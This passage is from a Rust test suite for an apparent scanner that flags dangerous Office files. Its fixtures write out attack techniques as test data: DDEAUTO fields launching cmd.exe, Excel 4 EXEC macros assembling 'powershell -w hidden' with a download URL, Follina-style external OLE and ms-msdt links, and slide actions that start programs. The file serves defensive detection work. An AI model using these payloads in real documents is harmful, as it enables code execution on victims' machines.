        );
        assert!(is_flat(flat.as_bytes()) && !is_flat(b"<?xml version=\"1.0\"?><a/>"));
        let features = examine(flat.as_bytes());
        assert_eq!(
            features.description,
            "Word document (Office Open XML in one XML file)"
        );
        for id in [
            "vba_macros",
            "auto_run_macro",
            "macros_in_xml_document",
            "dde_field",
        ] {
            assert!(features.has(id), "{id}");
        }

        // A Word 2003 XML file with its macros in an ActiveMime part
        let mut packed = b"ActiveMime".to_vec();
        packed.resize(50, 0);
        packed.extend(miniz_oxide::deflate::compress_to_vec_zlib(&project, 6));
        let old = format!(
            "{}<?xml version=\"1.0\"?>\r\n<w:wordDocument xmlns:w=\"http://schemas.microsoft.com/office/word/2003/wordml\"><w:docSuppData><w:binData w:name=\"editdata.mso\">{}</w:binData></w:docSuppData><w:body/></w:wordDocument>",
            '\u{feff}',
            to_base64(&packed)
        );
        assert!(is_flat(old.as_bytes()));
        let features = examine(old.as_bytes());
        assert_eq!(features.description, "Word 2003 XML document");
        assert!(features.has("activemime_object") && features.has("auto_run_macro"));
        assert!(!features.has("macros_in_xml_document"));
        // Broken files do no harm
        for length in (0..flat.len()).step_by(97) {
            examine(&flat.as_bytes()[..length]);
        }
    }

    #[test]
    fn a_template_from_outside_is_found() {
        let rels = relationship(
            "attachedTemplate",
            "https://example.test/t.dotm?a=1&amp;b=2",
            true,
        );
        let features = examine(&word("", &[("word/_rels/settings.xml.rels", &rels)]));
        assert_eq!(ids(&features), ["remote_template"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["word/_rels/settings.xml.rels: https://example.test/t.dotm?a=1&b=2"]
        );
        assert!(features
            .text
            .contains("https://example.test/t.dotm?a=1&b=2"));
        // A template on the reader's own disk is what Word writes itself
        let local = relationship(
            "attachedTemplate",
            "file:///C:\\Windows\\system32\\Letter.dotx",
            true,
        );
        assert_eq!(
            ids(&examine(&word(
                "",
                &[("word/_rels/settings.xml.rels", &local)]
            ))),
            Vec::<&str>::new()
        );
        let shared = relationship("attachedTemplate", "file://198.51.100.7/share/t.dotm", true);
        assert_eq!(
            ids(&examine(&word(
                "",
                &[("word/_rels/settings.xml.rels", &shared)]
            ))),
            ["remote_template"]
        );
        let linked = relationship("oleObject", "file:///C:\\Data\\sheet.xlsx", true);
        assert_eq!(
            ids(&examine(&word(
                "",
                &[("word/_rels/document.xml.rels", &linked)]
            ))),
            ["linked_object"]
        );
        // The same relationship inside the file is the usual case
        let inside = relationship(
            "attachedTemplate",
            "file:///C:/Templates/Normal.dotm",
            false,
        );
        assert_eq!(
            ids(&examine(&word(
                "",
                &[("word/_rels/settings.xml.rels", &inside)]
            ))),
            Vec::<&str>::new()
        );
    }

    #[test]
    fn objects_and_handlers_from_outside_are_found() {
        let mhtml = relationship(
            "oleObject",
            "mhtml:http://example.test/x.html!x-usc:http://example.test/x.html",
            true,
        );
        assert_eq!(
            ids(&examine(&word(
                "",
                &[("word/_rels/document.xml.rels", &mhtml)]
            ))),
            ["mhtml_link", "external_object"]
        );

        let follina = relationship("oleObject", "https://example.test/p.html!", true);
        assert_eq!(
            ids(&examine(&word(
                "",
                &[("word/_rels/document.xml.rels", &follina)]
            ))),
            ["external_object"]
        );
        let handler = relationship("hyperlink", "ms-msdt:/id PCWDiagnostic /skip force", true);
        assert_eq!(
            ids(&examine(&word(
                "",
                &[("word/_rels/document.xml.rels", &handler)]
            ))),
            ["handler_link"]
        );
    }

    #[test]
    fn media_from_outside_is_told_by_where_it_comes_from() {
        let web = relationship("image", "http://example.test/pixel.png", true);
        assert_eq!(
            ids(&examine(&word(
                "",
                &[("word/_rels/document.xml.rels", &web)]
            ))),
            ["external_media"]
        );
        let share = relationship("image", "\\\\198.51.100.7\\share\\a.png", true);
        assert_eq!(
            ids(&examine(&word(
                "",
                &[("word/_rels/document.xml.rels", &share)]
            ))),
            ["share_link"]
        );
        let link = relationship("hyperlink", "https://example.test/", true);
        let features = examine(&word("", &[("word/_rels/document.xml.rels", &link)]));
        assert_eq!(ids(&features), Vec::<&str>::new());
        assert!(features.text.contains("https://example.test/"));
    }

    #[test]
    fn dde_fields_are_found_also_when_split_into_pieces() {
        let body = r#"<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> DDE</w:instrText></w:r><w:r><w:instrText xml:space="preserve">AUTO c:\\windows\\system32\\cmd.exe "/k calc.exe" </w:instrText></w:r></w:p>"#;
        let features = examine(&word(body, &[]));
        assert_eq!(ids(&features), ["dde_field"]);
        assert!(features.indicators[0].evidence[0].contains("DDEAUTO c:"));

        let simple = r#"<w:fldSimple w:instr=" DDE excel &quot;x&quot; "/>"#;
        assert_eq!(ids(&examine(&word(simple, &[]))), ["dde_field"]);
        let harmless = r#"<w:fldSimple w:instr=" PAGE "/><w:instrText> ADDRESS </w:instrText>"#;
        assert_eq!(ids(&examine(&word(harmless, &[]))), Vec::<&str>::new());
        let include = r#"<w:instrText> INCLUDEPICTURE "http://example.test/a.png" </w:instrText>"#;
        assert_eq!(ids(&examine(&word(include, &[]))), ["remote_include"]);
    }

    #[test]
    fn what_starts_programs_in_a_workbook_is_found() {
        let workbook = br#"<workbook><sheets><sheet name="Sheet1" sheetId="1"/><sheet name="Macro1" sheetId="2" state="veryHidden"/></sheets><definedNames><definedName name="_xlnm.Auto_Open">Macro1!$A$1</definedName></definedNames></workbook>"#;
        let link =
            br#"<externalLink><ddeLink ddeService="cmd" ddeTopic="/c calc.exe"/></externalLink>"#;
        let strings = br#"<sst><si><t>=cmd|'/c powershell -w hidden'!A1</t></si><si><t>total = a | b</t></si></sst>"#;
        let features = examine(&excel(&[
            ("xl/workbook.xml", workbook),
            ("xl/macrosheets/sheet1.xml", b"<xm:macrosheet/>"),
            ("xl/externalLinks/externalLink1.xml", link),
            ("xl/sharedStrings.xml", strings),
            ("customUI/customUI.xml", br#"<customUI xmlns="http://schemas.microsoft.com/office/2006/01/customui" onLoad="Start"/>"#),
        ]));
        assert_eq!(
            ids(&features),
            [
                "auto_start_name",
                "hidden_sheet",
                "excel4_macros",
                "dde_link",
                "dde_formula",
                "ribbon_auto_start"
            ]
        );
        assert_eq!(features.description, "Excel workbook (Office Open XML)");
        assert_eq!(
            features.indicators[3].evidence,
            ["xl/externalLinks/externalLink1.xml: cmd|/c calc.exe"]
        );
        assert_eq!(features.indicators[4].count, 1);
    }

    #[test]
    fn embedded_files_are_listed_and_looked_into() {
        let mut equation = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1 ".to_vec();
        equation.extend(EQUATION_EDITOR);
        let chunk = crate::rtf::samples::rtf(&crate::rtf::samples::object_group(
            "Package",
            &crate::rtf::samples::package("a.exe", b"MZ program"),
        ));
        let features = examine(&word(
            "",
            &[
                ("word/embeddings/oleObject1.bin", &equation),
                ("word/embeddings/program.bin", b"MZ\x90\x00"),
                ("word/afchunk.rtf", &chunk),
                ("word/activeX/activeX1.bin", b"control"),
                ("word/media/image1.png", b"\x89PNG"),
            ],
        ));
        assert_eq!(
            ids(&features),
            [
                "embedded_object",
                "equation_editor",
                "embedded_program",
                "object_class",
                "ole_object",
                "packaged_file",
                "activex_control"
            ]
        );
        let names: Vec<&str> = features
            .embedded
            .iter()
            .map(|embedded| embedded.name.as_str())
            .collect();
        assert_eq!(
            names,
            [
                "word/embeddings/oleObject1.bin",
                "word/embeddings/program.bin",
                "word/afchunk.rtf",
                "word/afchunk.rtf: C:\\fakepath\\a.exe",
                "word/activeX/activeX1.bin"
            ]
        );
        let program = features
            .indicators
            .iter()
            .find(|indicator| indicator.id == "embedded_program")
            .unwrap();
        assert_eq!(program.count, 2);
    }

    #[test]
    fn a_document_inside_a_document_is_looked_into() {
        let rels = relationship("attachedTemplate", "https://example.test/t.dotm", true);
        let inner = word("", &[("word/_rels/settings.xml.rels", &rels)]);
        let middle = excel(&[
            ("xl/workbook.xml", b"<workbook/>"),
            ("xl/embeddings/Document1.docx", &inner),
        ]);
        let features = examine(&word("", &[("word/embeddings/Workbook1.xlsx", &middle)]));
        assert_eq!(ids(&features), ["embedded_object", "remote_template"]);
        let template = &features.indicators[1];
        assert_eq!(
            template.evidence,
            ["word/embeddings/Workbook1.xlsx: xl/embeddings/Document1.docx: word/_rels/settings.xml.rels: https://example.test/t.dotm"]
        );
        assert_eq!(features.indicators[0].count, 2);
        // Not without end
        let mut nested = inner;
        for _ in 0..6 {
            nested = word("", &[("word/embeddings/Document1.docx", &nested)]);
        }
        assert!(!examine(&nested).has("remote_template"));
    }

    #[test]
    fn the_formulas_of_excel4_macros_are_read() {
        let sheet = br#"<?xml version="1.0"?><xm:macrosheet xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"><sheetData><row r="1"><c r="A1"><f>EXEC(&quot;cmd /c calc&quot;)</f><v>1</v></c><c r="B1"><v>5</v></c></row><row r="2"><c r="A2" t="b"><f>HALT()</f><v>1</v></c></row></sheetData></xm:macrosheet>"#;
        let features = examine(&excel(&[
            ("xl/workbook.xml", b"<workbook/>"),
            ("xl/macrosheets/sheet1.xml", sheet),
        ]));
        assert_eq!(ids(&features), ["excel4_macros", "xlm_runs_program"]);
        assert_eq!(
            features.indicators[1].evidence,
            ["xl/macrosheets/sheet1.xml A1: EXEC(\"cmd /c calc\")"]
        );
    }

    #[test]
    fn what_excel4_macros_build_is_worked_out() {
        let workbook = br#"<workbook xmlns:r="x"><sheets><sheet name="Data" sheetId="1" r:id="rId1"/><sheet name="Macro1" sheetId="2" state="veryHidden" r:id="rId2"/></sheets><definedNames><definedName name="start">Data!$B$1</definedName></definedNames></workbook>"#;
        let related = br#"<Relationships><Relationship Id="rId1" Type="t" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="t" Target="macrosheets/sheet1.xml"/></Relationships>"#;
        let texts =
            br#"<sst><si><t>unused</t></si><si><r><t>power</t></r><r><t>shell </t></r></si></sst>"#;
        let data = br#"<worksheet><sheetData><row r="1"><c r="A1" t="s"><v>1</v></c><c r="B1" t="inlineStr"><is><t>-w hidden </t></is></c><c r="C1" s="2"/><c r="D1"><v>104</v></c></row></sheetData></worksheet>"#;
        let sheet = br#"<xm:macrosheet><sheetData><row r="1"><c r="A1"><f>CHAR(Data!D1)&amp;"ttp://198.51.100.7/a"</f><v>0</v></c></row><row r="2"><c r="A2" t="b"><f>EXEC(Data!A1&amp;start&amp;A1)</f><v>1</v></c></row></sheetData></xm:macrosheet>"#;
        let features = examine(&excel(&[
            ("xl/macrosheets/sheet1.xml", sheet),
            ("xl/workbook.xml", workbook),
            ("xl/_rels/workbook.xml.rels", related),
            ("xl/sharedStrings.xml", texts),
            ("xl/worksheets/sheet1.xml", data),
        ]));
        let worked = features
            .indicators
            .iter()
            .find(|indicator| indicator.id == "xlm_worked_out")
            .expect("worked out");
        assert_eq!(
            worked.evidence,
            [
                "xl/macrosheets/sheet1.xml A1: \"http://198.51.100.7/a\"",
                "xl/macrosheets/sheet1.xml A2: EXEC(\"powershell -w hidden http://198.51.100.7/a\")"
            ]
        );
        assert!(features.has("hidden_url"));
    }

    #[test]
    fn binary_workbooks_are_read() {
        use crate::xlsb::samples::{formula_cell, name, sheet, text_token};
        let mut workbook = sheet("Sheet1", 0, 1);
        workbook.extend(sheet("Macro1", 2, 2));
        workbook.extend(name("_xlnm.Auto_Open"));
        let mut tokens = text_token("powershell -w hidden http://198.51.100.7/a");
        tokens.extend([0x42, 1, 110, 0]);
        let features = examine(&excel(&[
            ("xl/workbook.bin", &workbook),
            ("xl/macrosheets/sheet1.bin", &formula_cell(0, 0, &tokens)),
            ("xl/printerSettings/printerSettings1.bin", &workbook),
        ]));
        assert_eq!(
            features.description,
            "Excel workbook (Office Open XML, binary)"
        );
        assert_eq!(
            ids(&features),
            [
                "hidden_sheet",
                "auto_start_name",
                "excel4_macros",
                "xlm_runs_program"
            ]
        );
        assert_eq!(features.indicators[0].evidence, ["Macro1 (veryHidden)"]);
        assert_eq!(
            features.indicators[3].evidence,
            ["xl/macrosheets/sheet1.bin A1: EXEC(\"powershell -w hidden http://198.51.100.7/a\")"]
        );
        assert!(features.text.contains("http://198.51.100.7/a"));
    }

    #[test]
    fn broken_files_do_no_harm() {
        let whole = word(
            "<w:p/>",
            &[(
                "word/_rels/document.xml.rels",
                &relationship("oleObject", "http://example.test/x", true),
            )],
        );
        for length in [0, 4, 30, 60, whole.len() / 2, whole.len() - 10] {
            examine(&whole[..length]);
        }
        let features = examine(b"PK\x03\x04 not really");
        assert_eq!(features.description, "Office document (Office Open XML)");
    }

    #[test]
    fn actions_of_a_presentation_that_start_programs_are_found() {
        let slide = br#"<p:sld><a:hlinkMouseOver r:id="rId2" action="ppaction://program"/><a:hlinkClick r:id="rId3" action="ppaction://hlinksldjump"/><a:hlinkClick r:id="" action="ppaction://macro?name=Module1.Start"/></p:sld>"#;
        let rels = br#"<Relationships><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="powershell.exe%20-w%20hidden" TargetMode="External"/><Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slide2.xml"/></Relationships>"#;
        // The relationships are read whether they come before the slide or after it
        for parts in [
            [
                ("ppt/slides/slide1.xml", &slide[..]),
                ("ppt/slides/_rels/slide1.xml.rels", &rels[..]),
            ],
            [
                ("ppt/slides/_rels/slide1.xml.rels", &rels[..]),
                ("ppt/slides/slide1.xml", &slide[..]),
            ],
        ] {
            let mut files = vec![("[Content_Types].xml", TYPES.as_bytes())];
            files.extend(parts);
            let features = examine(&crate::zip::samples::zip(&files, true));
            assert_eq!(ids(&features), ["ppt_runs_macro", "ppt_runs_program"]);
            assert_eq!(
                features.indicators[1].evidence,
                ["ppt/slides/slide1.xml: when the mouse moves over a shape: powershell.exe -w hidden"]
            );
        }
        assert_eq!(percent_decoded("a%20b%zz%4"), "a b%zz%4");
    }

    #[test]
    fn a_settings_shortcut_that_is_embedded_is_read() {
        let shortcut = br#"<?xml version="1.0" encoding="UTF-8"?><PCSettings><SearchableContent xmlns="http://schemas.microsoft.com/Search/2013/SettingContent"><ApplicationInformation><DeepLink>%windir%\system32\cmd.exe /c
            calc.exe</DeepLink></ApplicationInformation></SearchableContent></PCSettings>"#;
        let features = examine(&word(
            "",
            &[("word/embeddings/a.SettingContent-ms", shortcut)],
        ));
        assert_eq!(
            ids(&features),
            [
                "embedded_object",
                "setting_content_command",
                "script_runs_program"
            ]
        );
        assert_eq!(
            features.indicators[1].evidence,
            [r"word/embeddings/a.SettingContent-ms: %windir%\system32\cmd.exe /c calc.exe"]
        );
        // Text that only names the tags is none
        let mut other = DocumentFeatures::default();
        assert!(!other.setting_content("x", b"<PCSettings></PCSettings>"));
        assert!(other.setting_content("x", b"<PCSettings><DeepLink>"));
    }

    #[test]
    fn what_a_document_says_about_itself_is_noted() {
        let core = br#"<cp:coreProperties><dc:title>Invoice</dc:title><dc:creator>A. Writer</dc:creator><cp:lastModifiedBy>  Some
            One </cp:lastModifiedBy><cp:revision>3</cp:revision><dcterms:created xsi:type="dcterms:W3CDTF">2024-01-02T03:04:05Z</dcterms:created></cp:coreProperties>"#;
        let app = br#"<Properties><Template>Normal.dotm</Template><Application>Microsoft Office Word</Application><Company></Company><AppVersion>16.0000</AppVersion></Properties>"#;
        let features = examine(&word(
            "",
            &[("docProps/core.xml", core), ("docProps/app.xml", app)],
        ));
        let said: Vec<(&str, &str)> = features
            .properties
            .iter()
            .map(|(name, value)| (name.as_str(), value.as_str()))
            .collect();
        assert_eq!(
            said,
            [
                ("application", "Microsoft Office Word"),
                ("application_version", "16.0000"),
                ("author", "A. Writer"),
                ("created", "2024-01-02T03:04:05Z"),
                ("last_modified_by", "Some One"),
                ("revision", "3"),
                ("template", "Normal.dotm"),
                ("title", "Invoice"),
            ]
        );
        // They are no indicators
        assert_eq!(ids(&features), Vec::<&str>::new());
    }
    #[test]
    fn a_qr_code_in_a_picture_of_the_document_is_read() {
        use crate::qr::samples::{ADDRESS, GIF, PNG};
        let features = examine(&word(
            "<w:p><w:r><w:t>Scan the code to see the document</w:t></w:r></w:p>",
            &[
                ("word/media/image1.png", PNG),
                ("word/media/image2.gif", GIF),
                ("word/media/image3.png", b"\x89PNG and nothing more"),
                ("word/fonts/font1.odttf", PNG),
            ],
        ));
        assert_eq!(ids(&features), ["qr_code_url", "qr_code"]);
        assert_eq!(
            features.indicators[0].evidence,
            [format!("word/media/image1.png: {ADDRESS}")]
        );
        assert!(features.text.contains(ADDRESS));
        // The pictures are not listed as embedded files
        assert!(features.embedded.is_empty());
    }
}
